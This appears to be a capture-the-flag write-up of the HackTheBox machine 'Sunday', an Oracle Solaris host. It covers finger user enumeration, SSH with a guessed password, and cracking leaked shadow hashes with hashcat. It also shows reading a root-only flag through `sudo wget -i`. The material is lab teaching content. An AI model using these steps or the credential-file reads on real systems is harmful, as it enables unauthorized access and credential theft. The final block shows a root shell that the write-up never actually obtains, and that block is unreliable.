---
layout: post
title: "HTB - Sunday"
date: 2026-12-29
categories: [HackTheBox, Solaris]
tags: [htb, writeup, solaris, finger, user-enum, ssh, shadow-backup, hashcat, sha256crypt, sudo, wget, gtfoBins, privesc]
description: "Finger user enumeration plus a leaked shadow backup yields credentials; sudo wget -i is tricked into leaking the root flag via a DNS resolution error."
---

# Enumeration

A full TCP scan reveals a sparse set of services, several of them legacy:

```
PORT      STATE SERVICE   REASON
79/tcp    open  finger    syn-ack ttl 59
111/tcp   open  rpcbind   syn-ack ttl 63
515/tcp   open  printer   syn-ack ttl 63
6787/tcp  open  smc-admin syn-ack ttl 63
22022/tcp open  unknown   syn-ack ttl 63
```

Port 22022 speaks SSH (confirmed on connect, ED25519 host key). The interesting
service is **finger on 79**: it is rarely firewalled and it leaks login names
and last-login information.

---

# Foothold

## Finger User Enumeration

`finger-user-enum` against the SecLists name list turns up a handful of real
accounts. The useful ones:

```
root@10.129.163.120: root     Super-User            console      <Dec  7, 2023>
sammy@10.129.163.120: sammy           ???            ssh          <May  6, 2025> 10.10.14.68
sunny@10.129.163.120: sunny           ???            ssh          <Apr 13, 2022> 10.10.14.13
```

Two human users — `sammy` and `sunny` — both with SSH login history.

## SSH Access — sunny

Old HTB boxes use the machine name as the password. `sunny` / `sunday`:

```bash
ssh sunny@10.129.163.120 -p 22022
# Password: sunday
sunny@sunday:~$ whoami
sunny
```

The box is Oracle Solaris 11.4.42.111.0:

```
Oracle Solaris 11.4.42.111.0                  Assembled December 2021
```

## Leaked Shadow Backup — Cracking sammy's Hash

Inside `/backup`, a stray copy of the agent/shadow file is readable by `sunny`:

```bash
sunny@sunday:/backup$ ls
agent22.backup  shadow.backup
sunny@sunday:/backup$ strings agent22.backup
mysql:NP:::::::
openldap:*LK*:::::::
webservd:*LK*:::::::
postgres:NP:::::::
svctag:*LK*:6445::::::
nobody:*LK*:6445::::::
noaccess:*LK*:6445::::::
nobody4:*LK*:6445::::::
sammy:$5$Ebkn8jlK$i6SSPa0.u7Gd.0oJOT4T421N2OvsfXqAT1vCoYUOigB:6445::::::
sunny:$5$iRMbpnBv$Zh7s6D7ColnogCdiVE5Flz9vCZOMkUFxklRhhaShxv3:17636::::::
```

The hashes are SHA256-crypt (`$5$`), hashcat mode 7400. Extracting `sammy`'s
and running it against rockyou cracks in about a minute:

```bash
echo '$5$Ebkn8jlK$i6SSPa0.u7Gd.0oJOT4T421N2OvsfXqAT1vCoYUOigB' > hash.txt
hashcat -m 7400 hash.txt /usr/share/wordlists/rockyou.txt
# $5$Ebkn8jlK$i6SSPa0.u7Gd.0oJOT4T421N2OvsfXqAT1vCoYUOigB:cooldude!
```

Switching to `sammy` and grabbing the user flag:

```bash
sammy@sunday:/backup$ su sammy
Password: cooldude!
sammy@sunday:/home/sammy$ cat user.txt
ee95634c3e98d097
```

---

# Privilege Escalation

## Root via sudo wget — `-i` Reads the Flag File

`sammy` has a clean GTFOBins target:

```bash
sammy@sunday:/backup$ sudo -l
User sammy may run the following commands on sunday:
    (root) NOPASSWD: /usr/bin/wget
```

(`sunny` also has one — `(root) NOPASSWD: /root/troll` — but it leads nowhere.)

GNU wget's `-i/--input-file` option normally expects a file of URLs, but it
also happily reads a **single local file** and treats its contents as a URL.
Running it as root with `-i /root/root.txt`, wget reads the flag, interprets
its contents as a hostname, and then dutifully prints them in the
"Resolving..." error line:

```bash
sammy@sunday:/backup$ sudo /usr/bin/wget -i /root/root.txt
--2026-12-29 13:53:31--  http://3633e74607321d351d28b6bee096fb85/
Resolving 3633e74607321d351d28b6bee096fb85 (3633e74607321d351d28b6bee096fb85)... failed: temporary name resolution failure.
wget: unable to resolve host address '3633e74607321d351d28b6bee096fb85'
```

The root flag leaks in the DNS-resolution error: `3633e74607321d351d28b6bee096fb85`.

```
whoami
root
cat /root/root.txt
3633e74607321d351d28b6bee096fb85
```